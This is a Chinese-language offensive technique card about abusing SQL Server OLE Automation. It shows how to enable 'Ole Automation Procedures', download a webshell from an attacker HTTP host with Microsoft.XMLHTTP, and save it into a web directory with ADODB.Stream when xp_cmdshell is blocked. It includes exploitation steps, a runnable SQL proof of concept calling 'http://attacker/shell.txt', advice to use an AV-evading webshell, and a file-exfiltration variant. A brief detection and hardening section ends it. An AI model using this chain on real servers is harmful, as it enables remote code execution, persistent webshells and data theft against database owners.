---
id: web-generic-sqli-mssql-ole-xmlhttp-adodb-stream-webshell-download
title: MSSQL OLE 自动化 XMLHTTP + ADODB.Stream：xp_cmdshell 不可用时远程下载文件并写入 Web 目录落地 webshell
type: scenario
domain: web
path: web/generic/sqli
technique: mssql-ole-xmlhttp-adodb-stream-file-write
aliases:
- sp_OACreate 下载 webshell
- Microsoft.XMLHTTP
- ADODB.Stream SaveToFile
- OLE 自动化写文件
- sp_OAMethod 写文件
tags:
- mssql
- sqlserver
- ole-automation
- sp-oacreate
- adodb-stream
- xmlhttp
- webshell
- file-write
- rce
cve: []
severity: high
confidence: medium
status: verified
created: '2026-11-16'
updated: '2026-11-16'
verification:
  verified_by: verifier-V842
  verified_at: '2026-11-16T03:20:45+08:00'
  notes: 已对照原文与47张图核对；PoC由原文片段整理，SaveToFile参数说明按原文示例(1)修正；未实测
---

## 一句话结论

当 `xp_cmdshell` 被禁用但 OLE 自动化可以开启时，拿到 sysadmin 的攻击者可用 `sp_OACreate` 创建 `Microsoft.XMLHTTP` 对象 GET 远程载荷，再用 `ADODB.Stream` 以二进制模式把 `responseBody` 写入目标 Web 目录（如 `C:\test\s.aspx`），无需创建子进程即可落地 webshell 或任意文件。

## 原理

- `sp_OACreate` 能在 SQL Server 进程内实例化任意已注册 COM 对象，并通过 `sp_OAMethod`/`sp_OASetProperty`/`sp_OAGetProperty` 调用其方法与属性；整个链只使用 OLE 自动化，不起 `cmd.exe`。
- `Microsoft.XMLHTTP` 提供同步 HTTP 客户端：`Open('GET', url, false)` + `Send()` 后从 `responseBody` 属性取回二进制响应。
- `ADODB.Stream` 提供二进制流写文件能力：`Type=1`（adTypeBinary）、`Mode=3`（adModeReadWrite）、`Open`、`Write(<bytes>)`、`SaveToFile(path, 1)`（adSaveCreateNotExist；传 2 则覆盖已有文件）。
- 两个能力叠加：SQL Server 服务账户既发起 HTTP 下载，又直接写磁盘，因此 `xp_cmdshell`、命令行派生被 AV/RASP/策略拦截时仍可落地 webshell；前提只是 `Ole Automation Procedures` 可启用。
- 限制：`responseBody` 取到的是 `varbinary`，示例声明 `varbinary(8000)`，大文件需要分段或改走其它通道；目标目录必须对服务账户可写，且后缀能被 Web 服务器解析。

## 触发条件

- 当前登录为 sysadmin，能执行 `sp_configure 'Ole Automation Procedures', 1`（默认关闭）。
- SQL Server 进程可出网访问攻击者 HTTP 载荷地址。
- SQL Server 服务账户对目标 Web 目录有写权限（站库同机或目录共享权限）。
- 写入后缀被 IIS/.NET 解析（.aspx/.asp/.ashx 等）。

## 利用步骤

1. 开启 OLE 自动化：`sp_configure 'show advanced options',1; RECONFIGURE WITH OVERRIDE; sp_configure 'Ole Automation Procedures',1; RECONFIGURE WITH OVERRIDE;`。
2. 在攻击者 HTTP 服务放置免杀 webshell 文本（如 JScript 一句话）。
3. 用 XMLHTTP 下载并读 `responseBody`，用 ADODB.Stream 写入 Web 目录。
4. 访问落地文件验证命令执行。
5. 清理：删除落地文件，按需关闭 OLE 自动化。

## PoC

```sql
exec sp_configure 'show advanced options', 1; RECONFIGURE WITH OVERRIDE;
exec sp_configure 'Ole Automation Procedures', 1; RECONFIGURE WITH OVERRIDE;

DECLARE @B varbinary(8000), @hr int, @http INT, @down INT;
exec sp_oacreate 'Microsoft.XMLHTTP', @http output;
EXEC @hr = sp_oamethod @http, 'Open', null, 'GET', 'http://attacker/shell.txt', 0;
EXEC @hr = sp_oamethod @http, 'Send', null;
EXEC @hr = sp_OAGetProperty @http, 'responseBody', @B output;

exec sp_oacreate 'ADODB.Stream', @down output;
EXEC @hr = sp_OASetProperty @down, 'Type', 1;
EXEC @hr = sp_OASetProperty @down, 'mode', 3;
EXEC @hr = sp_oamethod @down, 'Open', null;
EXEC @hr = sp_oamethod @down, 'Write', null, @B;
EXEC @hr = sp_oamethod @down, 'SaveToFile', null, 'C:\test\s.aspx', 1;
```

## 变体与关联

- 反向利用：ADODB.Stream 读取服务账户可读的本地文件，再经 XMLHTTP POST 外带，可作为无 xp_cmdshell 的文件外带通道。
- 对象替换：`Scripting.FileSystemObject` 写文本文件；`Shell.Application`/`WScript.Shell` 执行命令（见关联卡）；`Msxml2.XMLHTTP` 版本化 ProgID。
- 若 OLE 自动化也被禁用，可改用备份/日志备份写文件（见关联卡）或 CLR。
- 关联：[[web-generic-sqli-mssql-stacked-xp-cmdshell]]（OLE 自动化执行命令的基础链）、[[web-generic-sqli-mssql-backup-sp-makewebtask-webshell]]（另一条无 xp_cmdshell 的写文件路线）、[[web-generic-sqli-mssql-noecho-command-output-bulkinsert-readback]]（无回显命令的结果读回）。

## 检测与防御

- 检测：ERRORLOG 中 `Ole Automation Procedures changed from 0 to 1`；sqlservr.exe 进程内的非常规 HTTP 请求与其后 Web 目录新增脚本文件；`sp_OACreate`/`sp_OAMethod` 调用审计；`ADODB.Stream`、`Microsoft.XMLHTTP` 等 ProgID 在 SQL 文本中出现。
- 修复：生产环境保持 `Ole Automation Procedures` 关闭并用策略锁定；应用账户禁止 sysadmin；Web 目录与数据库服务账户隔离写权限；参数化查询消除注入入口。
- 加固：出站 HTTP 白名单；对 `sp_configure` 变更告警；限制 SQL Server 服务账户的目录写权限。
